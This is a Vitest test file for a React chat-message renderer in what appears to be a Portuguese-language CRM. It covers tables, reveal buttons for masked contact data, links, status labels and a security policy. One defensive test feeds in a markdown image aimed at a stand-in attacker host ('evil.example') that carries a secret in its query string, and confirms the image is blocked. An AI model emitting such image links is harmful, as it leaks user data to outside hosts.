import { fireEvent, render, screen, waitFor } from "@testing-library/react";
import { MemoryRouter } from "react-router";
import { describe, expect, it, vi } from "vitest";

import { revealPII } from "../../services/ai.service";
import { MessageContent } from "./MessageContent";

vi.mock("../../services/ai.service", async () => {
  const actual = await vi.importActual<typeof import("../../services/ai.service")>("../../services/ai.service");
  return {
    ...actual,
    revealPII: vi.fn(),
  };
});

describe("MessageContent", () => {
  it("renderiza tabela com caption e uma versão em cards para o mobile", () => {
    render(
      <MessageContent
        content={"| Nome | Perfil | Status |\n| --- | --- | --- |\n| Gino | admin | Ativo |"}
      />,
    );

    expect(screen.getByText("Tabela da resposta")).toBeInTheDocument();
    expect(screen.getAllByText("Nome").length).toBeGreaterThan(0);
    expect(screen.getAllByText("Gino")).toHaveLength(2);
    expect(screen.getAllByText("Perfil").length).toBeGreaterThan(0);
    expect(document.querySelectorAll(".rounded-xl")).toHaveLength(1);
  });

  it("preserva e-mail e telefone reveláveis em listas Markdown e mantém valor revelado após re-render", async () => {
    vi.mocked(revealPII).mockResolvedValue({
      token: "«PII:FONE:1»",
      kind: "phone",
      value: "(88) 99988-7766",
      masked: "***7766",
      expires_in_seconds: 30,
      target_entity: "chat",
    });

    const revealable = [
      { token: "«PII:EMAIL:1»", kind: "email" as const, masked: "m***a@exemplo.com.br" },
      { token: "«PII:FONE:1»", kind: "phone" as const, masked: "***7766" },
    ];
    const content = "- E-mail: m***a@exemplo.com.br\n- CPF: ***4725\n- FONE: ***7766";

    const { rerender } = render(
      <MemoryRouter>
        <MessageContent content={content} revealablePii={revealable} conversationId="conv-1" />
      </MemoryRouter>,
    );

    expect(screen.getByText("m***a@exemplo.com.br")).toBeInTheDocument();
    const revealButtons = screen.getAllByRole("button", { name: "Revelar contato" });
    expect(revealButtons).toHaveLength(2);

    fireEvent.click(revealButtons[1]);

    await waitFor(() => {
      expect(screen.getByText("(88) 99988-7766")).toBeInTheDocument();
    });

    rerender(
      <MemoryRouter>
        <MessageContent content={content} revealablePii={[...revealable]} conversationId="conv-1" />
      </MemoryRouter>,
    );

    expect(screen.getByText("(88) 99988-7766")).toBeInTheDocument();
  });
});

describe("MessageContent links", () => {
  it("normaliza link de imóvel para a rota canônica", () => {
    render(
      <MemoryRouter>
        <MessageContent content={"[Abrir imóvel](/properties/abc-123)"} />
      </MemoryRouter>,
    );

    expect(screen.getByRole("link", { name: "Abrir imóvel" })).toHaveAttribute("href", "/imoveis/abc-123");
  });

  it("renderiza negrito Markdown junto a telefones mascarados com asteriscos", () => {
    const { container } = render(
      <MemoryRouter>
        <MessageContent content={"**Composição do repasse (venda):** **R$ 2.538.000,00** em **1 repasse**. Tel ***5432"} />
      </MemoryRouter>,
    );

    const strongs = Array.from(container.querySelectorAll("strong")).map((el) => el.textContent);
    expect(strongs).toEqual(["Composição do repasse (venda):", "R$ 2.538.000,00", "1 repasse"]);
    expect(screen.getByText(/\*\*\*5432/)).toBeInTheDocument();
  });

  it("traduz status técnicos em prose e code inline preservando caminhos internos", () => {
    const md = [
      "Etapa atual em NEGOTIATION, PROPOSAL ou ANALYSIS; proposta `ACCEPTED` e etapa `CONTRACT`.",
      "",
      "| Indicador | Fonte |",
      "| --- | --- |",
      "| Negócio | `data[0]` — status `CONTRACT` |",
      "",
      "Veja em [/financeiro/repasses](/financeiro/repasses).",
    ].join("\n");

    render(
      <MemoryRouter>
        <MessageContent content={md} />
      </MemoryRouter>,
    );

    expect(screen.getByText(/em negociação, proposta ou em análise/i)).toBeInTheDocument();
    expect(screen.getByText("Aceito")).toBeInTheDocument();
    expect(screen.getAllByText("Contrato").length).toBeGreaterThan(0);
    expect(screen.getAllByText("data[0]")).toHaveLength(2);
    expect(screen.getByRole("link", { name: "/financeiro/repasses" })).toHaveAttribute("href", "/financeiro/repasses");
  });

  it("intercepta JSON estrito do protocolo A2UI em blocos pré-formatados em vez de exibir JsonTable cru", () => {
    const rawPre = [
      "```",
      JSON.stringify([
        { type: "createSurface", surfaceId: "guard-1", title: "Resumo da esteira" },
        {
          type: "updateComponents",
          surfaceId: "guard-1",
          components: [{ type: "SuiteeMetricCard", label: "Propostas", value: "1", tone: "ok" }],
        },
      ]),
      "```",
    ].join("\n");

    render(
      <MemoryRouter>
        <MessageContent content={rawPre} />
      </MemoryRouter>,
    );

    expect(screen.getByText("Resumo da esteira")).toBeInTheDocument();
    expect(screen.getByText("Propostas")).toBeInTheDocument();
    expect(screen.queryByText(/createSurface/i)).not.toBeInTheDocument();
  });

  it("bloqueia imagens externas no Markdown para evitar tracking pixel e exfiltração", () => {
    const { container } = render(
      <MemoryRouter>
        <MessageContent content={"![Tracker](https://evil.example/pixel.png?d=secret) ![Logo](/logo.png)"} />
      </MemoryRouter>,
    );

    const imgs = Array.from(container.querySelectorAll("img"));
    expect(imgs).toHaveLength(1);
    expect(imgs[0]).toHaveAttribute("src", "/logo.png");
    expect(screen.getByText("[Tracker]")).toBeInTheDocument();
  });

  it("omite blocos de código executável mesmo durante streaming", () => {
    render(
      <MemoryRouter>
        <MessageContent content={"Resultado: **1060**\n\n```python\nprint(1060)\n```"} />
      </MemoryRouter>,
    );

    expect(screen.getByText("1060")).toBeInTheDocument();
    expect(screen.queryByText(/print\(1060\)/)).not.toBeInTheDocument();
    expect(screen.getByText(/Bloco de código omitido por política de segurança/i)).toBeInTheDocument();
  });
});
